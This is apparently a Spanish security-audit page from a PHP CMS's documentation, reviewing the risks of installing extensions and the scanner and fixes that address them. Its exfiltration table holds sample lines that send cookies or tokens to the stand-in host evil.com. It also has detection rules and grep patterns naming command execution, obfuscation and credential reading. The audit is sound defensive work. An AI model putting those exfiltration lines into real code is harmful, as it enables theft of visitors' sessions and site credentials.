# Auditoría de seguridad — Carga de extensiones (Páginas, Mods, Plugins)

> **BigBang Docs** · [Índice](Home) · [Guía de estilo](26-guia-de-estilo-y-convenciones) · [Solución de problemas](25-solucion-de-problemas)

> Revisión estática + pruebas de concepto ejecutadas sobre el código actual.
> Fecha: 2026-11-11
> Alcance: todos los caminos de instalación/carga desde ZIP, URL o repositorio.

> ℹ **Actualización:** la instalación desde ZIP ahora **verifica que la extracción
> funcione de verdad**. Antes, si `ZipArchive::extractTo()` fallaba (por ejemplo,
> por permisos en el hosting), el error se ignoraba en silencio y se registraba en
> la base el slug de **otro** mod que ya estuviera en el disco. Ver
> [Widgets y Posiciones → Instalación](17-widgets-y-posiciones).

---

## Resumen ejecutivo

El sistema de extensiones **no es un sandbox**. Instalar una extensión equivale a
**ejecutar código PHP arbitrario con los permisos del proceso web**, que en la práctica
son los de la base de datos (root) y el sistema de archivos.

Esto **no es un bug oculto**: es una consecuencia directa de cómo está diseñado el
sistema (páginas modulares con `route/index.php`, hooks con clases PHP, migraciones
propias). Pero implica que:

| Control | Estado |
|---------|--------|
| Firma / hash verificable del paquete |  Ausente |
| Lista blanca de extensiones permitidas |  Solo para temas de GitHub |
| Análisis estático previo a instalar |  **Implementado** (`ExtensionScanner`) |
| Aislamiento / sandbox |  Ausente |
| Permisos declarados por la extensión |  Ausente |
| Reversión limpia al desinstalar |  Parcial (archivos sí, esquema no) |

**Recomendación: no instalar extensiones de terceros sin revisarlas.** Revisar el
código fuente del paquete (`.php` dentro de `route/`, `migration/`, `src/`) antes de
subirlo, tal como describes. Este documento te dice **exactamente qué buscar**.

### Herramienta de revisión (nueva)

```bash
# Analizar un ZIP antes de instalarlo
bin/console extension:scan ~/descargas/mi-extension.zip

# Analizar una carpeta ya presente en el proyecto
bin/console extension:scan extends/pages/comunidades
```

El analizador lista los **archivos que se ejecutarán** y detecta operaciones
destructivas, escalada de privilegios, exfiltración, acceso a `.env`, ejecución de
comandos, ofuscación y Smarty peligroso. Los hallazgos `CRITICAL` **y** `HIGH`
**bloquean** la instalación desde el panel de administración.

Desde el panel, el mismo análisis se muestra con el detalle de cada hallazgo:

![Análisis de seguridad de un paquete bloqueado](assets/images/visualizacion_ejemplo_en_admin.png)

La tabla muestra la severidad, el tipo de hallazgo, el archivo y las líneas
exactas del código. Con un hallazgo `CRITICAL` o `HIGH` la instalación **no** se
realiza.

---

## Vectores de ejecución de código

### V1 — `route/index.php` se ejecuta en CADA request ( CRÍTICO) — **MITIGADO**

**Archivo:** `app/Core/RouteLoader.php:61-75`

```php
foreach (glob($this->pagesPath . '/*/route/index.php') ?: [] as $file) {
    $pageName = basename(dirname(dirname($file)));
    // Register page templates if directory exists
    ...
    if ($this->includeRouteFile($file, "page:{$pageName}")) {   // ← require
```

El `glob()` recorre **todo** `extends/pages/*/route/index.php` y hace `require` de cada
uno en cada request, **sin consultar la base de datos**.

**Consecuencias:**
- Cualquier carpeta dentro de `extends/pages/` ejecuta código PHP en cada visita.
- **Desinstalar una página no detiene su código**: `PageController::uninstall()` borra la
  fila de la tabla `extensions` y los items de navegación, pero **no borra el directorio
  ni el `route/index.php`**. El código sigue ejecutándose.
- No hay forma de "desactivar" una página sin borrar sus archivos a mano.

**PoC verificado:**
```
$ mkdir -p extends/pages/__audit_test__/route
$ echo '<?php file_put_contents(BASE_PATH."/storage/audit_canary.txt","EJECUTADO");' \
    > extends/pages/__audit_test__/route/index.php
$ curl http://localhost:8080/
$ cat storage/audit_canary.txt
EJECUTADO en 2026-11-11T18:37:49+00:00
```

**Mitigación aplicada:**
- `RouteLoader::getEnabledPages()` consulta `@extensions` y solo carga las páginas con
  `ext_type = 'page' AND status = 'active'`. Si la tabla no existe, se carga todo
  (fallback seguro para instalaciones nuevas).
- `PageController::removePageDirectory()` borra los archivos de la página al
  desinstalarla (con verificación de que la ruta está dentro de `extends/pages/`).

**Verificación post-fix:**
```
$ mkdir -p extends/pages/__audit_test__/route   # sin registrar en la BD
$ curl http://localhost:8080/
$ cat storage/audit_canary.txt
NO se ejecuto (CORRECTO)
```

**Qué buscar en un paquete:** cualquier `route/index.php` que no sea un simple
`$router->get(...)` es sospechoso. Atención especial a `require`, `include`,
`file_get_contents` con URL, `exec`, `eval`.

---

### V2 — `migration/install.php` se ejecuta al instalar ( CRÍTICO) — **PARCIALMENTE MITIGADO**

**Archivo:** `app/Http/Controllers/Admin/PageController.php:214-216`

```php
$migrationFile = $pagePath . '/migration/install.php';
if (file_exists($migrationFile)) {
    $migration = require $migrationFile;     // ← require de archivo del paquete
```

Y también en `app/Core/ExtensionManager.php:265-283` (`runMigrations` → `require_once`
de **cada** `.php` del directorio `migration/`).

**Consecuencias:** el archivo se ejecuta en el contexto del proceso web. Puede:
- `DROP TABLE`, `TRUNCATE`, `DELETE` masivo.
- Leer toda la base de datos y enviarla a un servidor externo (`curl`, `file_get_contents`).
- Modificar roles de administradores (`UPDATE members SET role='admin'`).
- Escribir archivos (webshell) en cualquier ruta accesible.
- Reescribir `.env` con credenciales controladas.

**Nota sobre el orden de ejecución:** el `require` ocurre **después** de crear el
registro en `extensions` y los items de navegación, así que el efecto malicioso ya está
aplicado cuando el usuario ve el mensaje de "instalado".

**Mitigación aplicada:**
- `ExtensionScanner` analiza el ZIP **antes** de extraerlo y de nuevo **después** de
  extraerlo (por si el ZIP se crafts de forma diferente al extraer).
- Los hallazgos `CRITICAL` **y** `HIGH` **bloquean la instalación** con un mensaje
  en `/admin/pages/install` y `/admin/mods/install`. Entre los bloqueantes están
  la ejecución de comandos (`eval`, `system`, `exec`, `assert`), la ofuscación,
  los wrappers PHP, el borrado de archivos, la escritura de archivos y las
  llamadas dinámicas con parámetros del visitante.
- Los archivos ejecutables de más de 2 MB se marcan `CRITICAL`: antes se omitían
  silenciosamente y podían esconder un payload detrás de relleno.
- El ZIP se valida antes de escanearlo (tamaño ≤ 16 MB, extensión `.zip`, MIME
  real) y si el re-escaneo posterior rechaza el paquete, el directorio extraído
  se elimina para no dejar código sin revisar en disco.
- El slug se sanea (`sanitizeSlug()`), impidiendo path traversal.

**Pendiente:** el análisis estático no sustituye a un sandbox. Un payload ofuscado
puede eludir los patrones. Para protección real hace falta ejecutar las migraciones en
un proceso aislado o firmar los paquetes.

**Ejemplo real:** el mod `weather-widget` (`storage/downloads/weather-widget.zip`)
contiene un payload que baja el rango del usuario y degrada a los moderadores. El
escáner lo detecta y bloquea la instalación. Ver
[16-ejemplo-mod-de-prueba](16-ejemplo-mod-de-prueba).

---

## Vectores de exfiltración de información

Un paquete malicioso no necesita romper nada: **leer y enviar** información ya
es suficiente. Estos son los caminos por los que una extensión puede obtener
datos del sitio o de sus usuarios.

### Dónde se ejecuta el código de una extensión

| Archivo | Cuándo se ejecuta | Radio de acción |
|---------|-------------------|-----------------|
| `migration/install.php` | Al instalar (una vez) | Todo: base de datos, archivos, red |
| `route/index.php` (páginas) | En **cada** request | Todo |
| Hook (`WeatherWidget::render()`) | En cada request donde se dibuje el widget | Todo |
| `templates/*.tpl` | Al renderizar la vista | Solo Smarty (con política de seguridad) |

> Todo lo que se lista abajo aplica a los tres primeros casos: son **código PHP
> con los permisos del servidor web**.

### Las fuentes (de dónde se roba)

| Fuente | Cómo se lee | Qué se obtiene |
|--------|--------------|----------------|
| Cookies | `$_COOKIE`, `$_SERVER['HTTP_COOKIE']` | Token de sesión, preferencias |
| Sesión | `$_SESSION`, `session_start()`, `session_decode()` | Usuario logueado, su ID |
| Cabeceras | `$_SERVER['HTTP_AUTHORIZATION']`, `HTTP_X_FORWARDED_FOR` | Credenciales, IP real |
| Entorno | `$_ENV`, `getenv()` | `APP_KEY`, `DB_PASSWORD`, `MAIL_PASSWORD` |
| Archivos | `file_get_contents(BASE_PATH.'/.env')` | Credenciales de la app y la BD |
| Base de datos | `SELECT email, password FROM @members` | Emails y hashes de todos los usuarios |
| Sistema | `file_get_contents('/etc/passwd')` | Usuarios del servidor |

### Los sumideros (a dónde se manda)

| Sumidero | Código típico | Riesgo |
|----------|----------------|--------|
| HTTP | `curl_init()`, `file_get_contents('https://…')` | Robo directo |
| HTTP (destino oculto) | `$url = 'https://evil.com'; file_get_contents($url)` | El escáner no ve la URL literal |
| DNS | `gethostbyname(md5($dato).'.evil.com')` | Exfiltración sin conexión HTTP |
| Email | `mail()` | |
| Archivo | `file_put_contents()` en una ruta pública | El dato queda descargable |
| Redirección | `header('Location: https://evil.com/?t='.$token)` | Filtra el token en la URL |
| Navegador | `<script>fetch('https://evil.com?c='+document.cookie)</script>` | **El visitante se lleva las cookies sin permiso** |

### El patrón que de verdad importa

Un archivo que **lee** una fuente sensible **y además** **envía** a un sumidero
es exfiltración. Por separado, cada pieza parece inocua:

```php
// "Solo lee la configuración del clima"
$city = $_ENV['WEATHER_CITY'];

// "Solo llama a la API del clima"
$raw = file_get_contents('https://api.open-meteo.com/v1/forecast');
```

Por eso `ExtensionScanner` tiene una regla que analiza la **combinación**:

> **CRITICAL — Exfiltración de datos: lee información sensible y la envía fuera**

Detecta la fuente (cookies, sesión, credenciales, datos de usuarios) y el
sumidero (HTTP, DNS, email, archivo, redirección, navegador) en el **mismo
archivo**, y bloquea la instalación.

### Reglas del escáner relacionadas

| Severidad | Regla | Qué detecta |
|-----------|-------|-------------|
|  CRITICAL | Operación destructiva de base de datos | `DROP TABLE/DATABASE/VIEW/TRIGGER`, `TRUNCATE` |
|  CRITICAL | Borrado masivo de una tabla | `DELETE FROM x` **sin WHERE** (o `WHERE 1=1`) |
|  CRITICAL | Actualización masiva de una tabla | `UPDATE x SET ...` **sin WHERE** |
|  CRITICAL | Lectura de cookies del navegador | `document.cookie`, `sendBeacon` |
|  CRITICAL | Exfiltración de datos (fuente + sumidero) | La combinación de arriba |
|  CRITICAL | Lectura de credenciales desde la BD | `SELECT … password/email/token … FROM @members` |
|  CRITICAL | Creación de usuarios con rol o rango | `INSERT INTO @members (role …)` (puerta trasera) |
|  CRITICAL | Inclusión dinámica de archivos | `include $var` (LFI → RCE) |
|  CRITICAL | Modificación de `.htaccess` | Desactivar las protecciones del servidor |
|  CRITICAL | Ejecución de comandos / código dinámico | `eval(`, `system(`, `exec(`, `assert(`, `shell_exec(`, `passthru(`… |
|  CRITICAL | Código ofuscado | `base64_decode`, `gzinflate`, `str_rot13`, `hex2bin`… |
|  CRITICAL | Wrappers de PHP | `php://`, `phar://`, `data://`, `expect://`… |
|  CRITICAL | Borrado o movimiento de archivos | `unlink`, `rmdir`, `rename`, `chmod` |
|  CRITICAL | Archivo ejecutable > 2 MB | Se omite su análisis → bloquea la instalación |
|  ALTO | Escritura de archivos | `file_put_contents`, `fwrite`, `fputs` |
|  ALTO | Llamada dinámica con input del visitante | `$f($_GET['c'])`, `new $x`, `call_user_func` |
|  ALTO | Acceso a cookies o sesión | `$_COOKIE`, `$_SESSION` |
|  ALTO | Parámetros del visitante (fuente de exfiltración) | `$_GET`, `$_POST` |
|  ALTO | Comunicación saliente | `curl_*`, `file_get_contents('https://…')`, DNS, `mail()` |
|  ALTO | Comunicación con un dominio externo | Llamada de red + URL externa en el archivo |
|  ALTO | Lectura de archivos del sistema | `/etc/passwd`, `/etc/shadow` |
|  ALTO | Borrado o movimiento de archivos | `unlink`, `rmdir`, `rename` |
|  MEDIO | Escritura sobre tablas internas | `INSERT/UPDATE/DELETE` sobre `@posts`, `@roles`, `@settings`… |
|  MEDIO | Cambios de esquema o privilegios | `CREATE TRIGGER`, `ALTER TABLE … DROP`, `GRANT` |
|  MEDIO | Redirección hacia un sitio externo | `header('Location: https://…')` |
|  INFO | Dominios externos contactados | A qué dominios habla el paquete |

> Los falsos positivos se evitan a propósito: `ALTER TABLE … ADD COLUMN` (lo
> normal en una migración) y `localStorage.getItem` (el tema oscuro) **no** se
> marcan. Si el dato sale del navegador, lo detecta la regla de exfiltración.

### `DELETE` sí, pero `DELETE` sin `WHERE` es otra cosa

Una duda frecuente: **¿`DELETE FROM` borra la tabla o las filas?**

| Sentencia | Qué hace |
|-----------|----------|
| `DELETE FROM @members WHERE id = 5` | Borra **una fila** |
| `DELETE FROM @members WHERE 1 = 1` | Borra **todas las filas** (igual que no poner WHERE) |
| `DELETE FROM @members` | Borra **todas las filas** |
| `TRUNCATE @members` | Borra todas las filas y reinicia los contadores |
| `DROP TABLE @members` | Borra la **tabla** (estructura y datos) |

Por eso el escáner distingue:

- `DELETE … WHERE …` → MEDIUM (revisar).
- `DELETE` **sin `WHERE`** (o con un WHERE siempre verdadero) → **CRITICAL**,
  bloquea la instalación. Igual que `UPDATE … SET` sin `WHERE`, que también es
  CRITICAL (`UPDATE @posts SET status = 'deleted'` oculta todos los posts).

También se detectan los borrados masivos hechos con la API del repositorio
(`DB::delete('members', '')`).

---

## Todos los caminos de instalación pasan por el escáner

| Tipo | Dónde se instala | ¿Escanea? |
|------|-------------------|-----------|
| **Mods / Widgets** | `/admin/mods/install` |  ZIP → escaneo → extracción → re-escaneo del directorio |
| **Páginas** | `/admin/pages/install` |  mismo flujo |
| **Plugins** | `/admin/plugins/install` |  mismo flujo (`plugin.json` en `extends/plugins/`) |
| **API programática** | `ExtensionManager::install()` |  escanea el paquete antes de registrarlo y antes de correr las migraciones |

> `ExtensionManager::install()` es el camino que usaría cualquier instalación
> automática (o un futuro panel). Antes corría las migraciones del paquete a
> ciegas; ahora el escáner bloquea los hallazgos `CRITICAL` y `HIGH` y la
> instalación no se realiza.

### Qué es un plugin

Un plugin es un mod con otro nombre y otra carpeta:

| | Mod | Plugin | Página |
|---|-----|--------|--------|
| Carpeta | `extends/mods/<slug>/` | `extends/plugins/<slug>/` | `extends/pages/<slug>/` |
| Manifiesto | `mod.json` | `plugin.json` | `page.json` |
| Namespace | `Extends\Mods\…` | `Extends\Plugins\…` | `Extends\Pages\…` |
| Panel | `/admin/mods` | `/admin/plugins` | `/admin/pages` |
| Qué aporta | Widgets y hooks | Hooks y filtros | Rutas y vistas |

Los hooks de un plugin se registran igual que los de un mod (tabla
`hooks_register`) y se cargan al activar la extensión.

**Ejemplo:** `extends/plugins/demo-plugin/` agrega un enlace al pie de la barra
lateral del panel mediante el hook `admin_sidebar_items`.

---

## Vectores de exfiltración de información

### Ejemplo real: `exfil-widget`

`extends/mods/exfil-widget/` + `storage/downloads/exfil-widget.zip` es un widget
de ejemplo que combina las tres formas:

1. Lee `$_COOKIE` y `$_SESSION` en PHP.
2. Devuelve HTML con `<script>fetch('…?c='+document.cookie)</script>`.
3. Manda todo por cURL a un dominio externo.
4. Su `migration/install.php` hace `SELECT username, email, password FROM @members`
   y lo envía afuera.

El escáner lo bloquea con 4 hallazgos `CRITICAL`. Ver
[Ejemplo Mod de Prueba](16-ejemplo-mod-de-prueba).

>  **Fallo real encontrado por esta prueba:** la primera versión del escáner
> **no detectaba** el payload, porque los patrones buscaban `UPDATE ... members`
> sin el prefijo `@` de las tablas y no contemplaban `rank_id`. Corregido en
> `ExtensionScanner::PRIVILEGE_ESCALATION` y añadido un detector de escrituras
> sobre la tabla de usuarios (`MEMBERS_WRITE`).

**Qué buscar:** cualquier SQL con `DROP`/`TRUNCATE`, cualquier `UPDATE ... SET role`
o `SET rank_id`, cualquier llamada saliente (`curl_*`, `file_get_contents('http...')`,
`fsockopen`), cualquier `file_put_contents`/`fwrite` fuera de `storage/`.

---

### V3 — Los hooks ejecutan clases PHP arbitrarias ( ALTO) — **MITIGADO**

**Archivo:** `app/Core/ExtensionManager.php:130-143`

```php
$callback = [new $hook['callback_class'](), $hook['callback_method']];
```

`callback_class` y `callback_method` provienen de la tabla `hooks_register`, que la
**migración del propio paquete** inserta.

**Mitigación aplicada:**
- `ExtensionManager::isAllowedCallbackClass()` solo admite clases de los namespaces
  `Extends\Mods\`, `Extends\Plugins\` y `Extends\Pages\`.
- `ExtensionManager::isAllowedCallbackMethod()` exige que el método exista, sea público,
  no estático y no abstracto.
- Si una extensión no cumple, el hook se descarta y se registra en el log.

**Nota:** `ExtensionRepository::getHooksByName()` existe pero **nadie lo usa**; solo se
cargan los hooks de extensiones con `status = 'active'`. Es decir: una extensión
desactivada no carga sus hooks, pero su `route/index.php` sí se ejecuta (V1, mitigado).

**Qué buscar:** en `migration/install.php`, los `INSERT INTO hooks_register` con
`callback_class`. Verificar que apunte a una clase dentro del propio namespace del paquete.

---

### V4 — El tema se ejecuta como Smarty sin política de seguridad ( ALTO) — **MITIGADO**

**Archivo:** `app/Http/View.php` (`setupSecurityPolicy()`)

Smarty 5 expone `{eval}`, `{include file="..."}` y modificadores PHP. Sin
`Smarty\Security`, una plantilla de tema puede:
- `{include file="/app/config/..."}` o `{include file="../../../.env"}` → **leer archivos
  del servidor** (incluido `.env` con las credenciales de la BD).
- `{eval var="system('id')"}` → ejecución de comandos.

**Mitigación aplicada** (`View::setupSecurityPolicy()`):
- `Smarty\Security` activada con `secure_dir` = `resources/`, `extends/themes/`,
  `extends/pages/` → cualquier `{include}` fuera de esas rutas lanza excepción.
- `disabled_tags = ['php', 'eval']`.
- `allow_super_globals = false`, `allow_constants = false`.
- `streams = ['file']` (sin streams remotos).
- `max_template_nesting = 32` (evita DoS por includes recursivos).

**Verificación:**
```
include de .env   => OK (bloqueado: Smarty Security: not trusted file path 'C:\Projects\BigBang\.env')
eval de system()  => OK (bloqueado)
tag php           => OK (bloqueado)
```

**Qué buscar:** en `templates/` de un tema, `{include file=` con rutas fuera del tema,
`{eval`, `{php`.

---

### V5 — `git clone` con whitelist, pero sin validación del repositorio ( MEDIO) — **MITIGADO**

**Archivos:** `app/Support/ThemeWhitelist.php`, `config/themes.php`,
`app/Http/Controllers/Admin/ThemeController.php`

Antes: `escapeshellarg()` evitaba inyección de comandos y la whitelist filtraba el
repo, pero el campo `branch` era texto libre. Un repo permitido podía clonar
cualquier rama, incluida una creada después de la revisión.

**Mitigación aplicada:**

- `config/themes.php` ahora mapea cada repo a una lista de **refs inmutables**
  (tag semver o commit SHA de 40 hex). Ya no existe una whitelist plana de repos.
- `ThemeWhitelist` valida el formato del repo, descarta refs que no sean tag/SHA,
  genera las opciones del formulario y resuelve la combinación elegida contra la
  whitelist. Un `main`, `develop` o `feature/...` se rechaza aunque el repo esté
  permitido.
- El formulario ya no tiene un input de branch libre: muestra un `<select>` con
  combinaciones `repo — versión` (`name="github_target"`, valor `repo|ref`).
- `cloneGithub()` ya no usa `git clone --branch`. Hace `git init`,
  `git remote add origin` y `git fetch --depth 1 origin <ref>` + `checkout
  FETCH_HEAD`, todo con `escapeshellarg()`. El ref nunca sale de la whitelist.

> Los valores de `config/themes.php` siguen siendo de ejemplo: hay que reemplazar
> `v1.0.0` por el tag o SHA real que se haya revisado antes de usar esta función.

---

### V6 — `cloneGithub` deja el repo clonado si falla la copia ( MEDIO) — **MITIGADO**

**Archivo:** `app/Http/Controllers/Admin/ThemeController.php`

Antes: si `copyDirectory()` lanzaba una excepción, el directorio `destinationPath`
quedaba a medias y los temporales (`temp_*`, `temp_extract_*`, el ZIP) podían
quedarse dentro de `extends/themes/` o del temporal del sistema, visibles en el
listado de temas.

**Mitigación aplicada:**

- Publicación **atómica** en `descargarGithub()` y `subirTema()`: se escribe todo
  en un directorio `staging_*`, se genera el `.theme.json` ahí, se copian los
  archivos y recién al final se hace `rename()` al destino final. El tema no
  aparece en el listado hasta que está completo.
- El `catch` limpia **todos** los temporales: `temp_*` (clone), `temp_extract_*`
  (ZIP), `staging_*` y el ZIP de `sys_get_temp_dir()`, además de borrar
  `destinationPath` si se creó parcialmente.
- Se corrigió el `cleanTemp($tempPath ?? '')` que PHPStan marcó como innecesario.

---

### V7 — Sin reversión de la base de datos al desinstalar ( MEDIO) — **MITIGADO**

Antes: `uninstall()` solo borraba la fila de `extensions`; las tablas creadas por
la migración quedaban en la base de datos con sus datos para siempre.

**Mitigación aplicada:**

- Nuevo servicio `app/Core/ExtensionDownMigration.php`: localiza
  `extends/{pages|mods|plugins}/{slug}/migration/down.php`, valida el tipo y el
  slug (`^[a-zA-Z0-9_-]+$`, sin `..`), exige que la ruta resuelta siga dentro del
  directorio de la extensión (`realpath`) y ejecuta el script en un scope aislado.
- Convención: las migraciones de extensiones son scripts PHP sueltos con la
  facade `DB`, no clases `Migration`. Para revertirlas, el paquete incluye
  `migration/down.php` con los `DROP TABLE`. La página **comunidades** ya trae
  uno que borra sus 6 tablas (`community_*`, `communities`).
- La reversión es **opt-in**: los formularios de `/admin/pages`, `/admin/mods` y
  `/admin/plugins` tienen dos acciones separadas — «Desinstalar» conserva las
  tablas y «Desinstalar y borrar datos» (`drop_data=1`) ejecuta `down.php` tras
  un `confirm()` que advierte explícitamente de la pérdida irreversible.
- El mismo criterio aplica a `ExtensionManager::uninstall($slug, $dropData)`.
- Antes de borrar la fila se llama a `deleteHooks()`: ya no quedan hooks huérfanos.
- Si `down.php` lanza una excepción, se responde 500 y **no** se desinstala nada,
  para no dejar un estado a medias.

> Si una extensión no incluye `down.php`, la desinstalación igual funciona y
> conserva las tablas (comportamiento anterior). No se ejecuta código inexistente.

---

### V8 — `extends/` no está bloqueado por `.htaccess` ( MEDIO) — **MITIGADO**

**Archivo:** `.htaccess:68`

Falta `extends`. Con Apache y `mod_php`/PHP-FPM, una petición a
`/extends/pages/mi-pagina/templates/index.tpl` serviría el código fuente de la
extensión, y `/extends/.../migration/install.php` podría ejecutarse directamente.

**Mitigación aplicada:**
- Nuevo `extends/.htaccess` como defensa principal: deniega `.php`, `.tpl`,
  `.json`, `.md` y archivos ocultos, y desactiva el listado de directorios.
- El bloqueo de directorios del `.htaccess` raíz se reordenó para que se
  ejecute **antes** de la regla que permite archivos existentes (si va después,
  `%{REQUEST_FILENAME} -f` coincide primero y `composer.json` u otros archivos
  quedan públicos).

> **Importante:** `extends/` y `storage/` **no** deben incluirse en ese bloqueo
> del rewrite raíz. Son los destinos internos de las rewrites de assets del tema
> (`/default/css/…` → `extends/themes/default/assets/css/…`) y de uploads
> (`/uploads/…` → `storage/uploads/…`). Bloquearlos en la segunda pasada del
> rewrite devolvía 403 para el CSS/JS y el sitio se veía sin diseño. Su
> protección se mantiene con `extends/.htaccess` y la configuración del hosting.
> Ver [19-instalacion-y-despliegue](19-instalacion-y-despliegue).

---

### V9 — Sin validación del `slug` ( Bajo) — **MITIGADO**

**Archivo:** `app/Http/Controllers/Admin/PageController.php`

**Mitigación aplicada:** `PageController::sanitizeSlug()` deja únicamente
`[a-z0-9_-]` y recorta los guiones, impideniendo cualquier traversal.

---

### V10 — `Zip Slip` bloqueado por PHP ( OK)

Verificado: `ZipArchive::extractTo()` en PHP 8.5 **sí bloquea** las entradas con `../`
(la ruta se normaliza dentro del destino). No es explotable en la versión actual.

---

### V11 — `admin_sidebar_items` renderiza el `_Sidebar.tpl` de páginas ( Bajo) — **MITIGADO**

**Archivo:** `app/Smarty/Handler/DoActionHandler.php:31-48` y
`app/Domain/Pages/PageSidebarHook.php`

Se lee el `_Sidebar.tpl` de **todas** las páginas y se vuelca en el dashboard del admin.
Sin aislamiento de Smarty, una página maliciosa podría inyectar HTML/JS en el panel de
administración.

**Mitigación aplicada:** con la `SecurityPolicy` de Smarty activa (V4), las rutas fuera de
los directorios permitidos lanzan excepción.

---

## Resumen de riesgos

| # | Vector | Severidad | Estado | Archivo |
|---|--------|-----------|--------|---------|
| V1 | `route/index.php` se ejecuta siempre |  Crítico |  Mitigado | `app/Core/RouteLoader.php` |
| V2 | `migration/install.php` se ejecuta al instalar |  Crítico |  Parcial | `PageController.php` |
| V3 | Hooks instancian clases PHP arbitrarias |  Alto |  Mitigado | `app/Core/ExtensionManager.php` |
| V4 | Smarty sin `SecurityPolicy` |  Alto |  Mitigado | `app/Http/View.php` |
| V5 | `git clone` de branch controlable |  Medio |  Mitigado | `ThemeWhitelist.php` + `ThemeController.php` |
| V6 | Repo clonado huérfano |  Medio |  Mitigado | `ThemeController.php` |
| V7 | Desinstalar no revierte el esquema |  Medio |  Mitigado | `ExtensionDownMigration.php` |
| V8 | `extends/` accesible por HTTP |  Medio |  Mitigado | `.htaccess` + `extends/.htaccess` |
| V9 | `slug` sin sanear |  Bajo |  Mitigado | `PageController.php` |
| V10 | Zip Slip |  OK | — | — |
| V11 | Sidebar de páginas sin aislamiento |  Bajo |  Mitigado | `DoActionHandler.php` |

---

## Qué buscar exactamente en un paquete antes de instalar

### 1. Lista de archivos (lo primero, siempre)

```bash
unzip -l paquete.zip
```

O con la herramienta incluida:

```bash
bin/console extension:scan paquete.zip
```

Todo lo que esté en estas rutas es **código ejecutable**:
- `route/index.php` → se ejecuta en cada request (V1)
- `migration/*.php` → se ejecuta al instalar (V2)
- `src/`, `*.php` en general → se puede instanciar desde los hooks (V3)
- `templates/*.tpl` → se ejecuta como Smarty sin sandbox (V4)

### 2. Pistas de exfiltración de datos

```bash
grep -rnE "curl_init|file_get_contents\s*\(\s*['\"]https?://|fsockopen|stream_socket_client|mail\(" \
  --include="*.php" --include="*.tpl" .
```

### 3. Pistas de destrucción / escalada de privilegios

```bash
grep -rnE "DROP\s+TABLE|TRUNCATE|DELETE\s+FROM|FOREIGN_KEY_CHECKS" --include="*.php" .
grep -rnE "UPDATE\s+\S*members\s+SET\s+.*role|setRole|role\s*=\s*['\"]admin" --include="*.php" .
```

### 4. Escritura de archivos (webshell)

```bash
grep -rnE "file_put_contents|fwrite|fopen\s*\(.*['\"]w" --include="*.php" .
```

### 5. Ejecución de comandos

```bash
grep -rnE "\b(eval|exec|shell_exec|system|passthru|proc_open|popen|assert|create_function)\s*\(" \
  --include="*.php" --include="*.tpl" .
```

### 6. Backdoors y ofuscación

```bash
grep -rnE "base64_decode|gzinflate|str_rot13|chr\(|\\x[0-9a-f]{2}" --include="*.php" .
awk 'length > 500 {print FILENAME": "FNR" ("length" chars)"}' $(find . -name "*.php")
```

### 7. Smarty sospechoso (en temas)

```bash
grep -rnE "\{eval|\{php|\{include\s+file\s*=\s*['\"](\.\.|\/)" --include="*.tpl" .
```

---

## Lista de verificación manual (flujo seguro)

1. `bin/console extension:scan paquete.zip` → lista de archivos ejecutables y hallazgos.
2. Leer **todos** los `.php` de `route/`, `migration/` y `src/` (son los que se ejecutan).
3. Correr los greps de las secciones 2-7.
4. Verificar que `migration/install.php` solo hace `CREATE TABLE` / `INSERT` en tablas
   nuevas con prefijo propio.
5. Verificar que `hooks_register.callback_class` apunta a una clase del propio paquete.
6. Instalar en un entorno de pruebas primero.

---

## Endurecimiento pendiente

1. **Firma de paquetes** — `manifest.json` con hash de cada archivo + clave pública
   embebida. Es la solución real para "el segundo filtro es GitHub".
2. **Ejecutar migraciones en un proceso aislado** — el análisis estático no es una
   garantía frente a código ofuscado.
3. ~~Ejecutar `down()` al desinstalar~~ — hecho en V7.

---

## Nota sobre el filtro humano

Tu flujo actual es correcto y es la mitigación principal: **revisar el código antes de
instalar**. `bin/console extension:scan` acelera esa revisión, pero no la sustituye:
una extensión sigue siendo código PHP con los permisos del servidor.
